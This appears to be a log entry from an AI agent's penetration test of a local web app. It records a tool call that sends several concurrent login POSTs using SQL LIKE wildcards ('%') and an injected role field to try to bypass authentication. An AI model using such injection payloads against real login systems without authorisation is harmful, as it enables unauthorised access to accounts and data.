# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 批量测试LIKE通配符与参数污染绕过

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, expect varied responses: 200 JSON with success:true indicates bypass, different message bodies indicate different code paths hit","directly_call_identifier":"sqlite_nonquote_injection_batch","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:5003","body":"username=%\u0026password=%\u0026role=employee","concurrent":5,"content-type":"application/x-www-form-urlencoded","method":"POST","paths":["/login","/login","/login","/login","/login"],"timeout":10},"human_readable_thought":"批量测试LIKE通配符与参数污染绕过"}
```

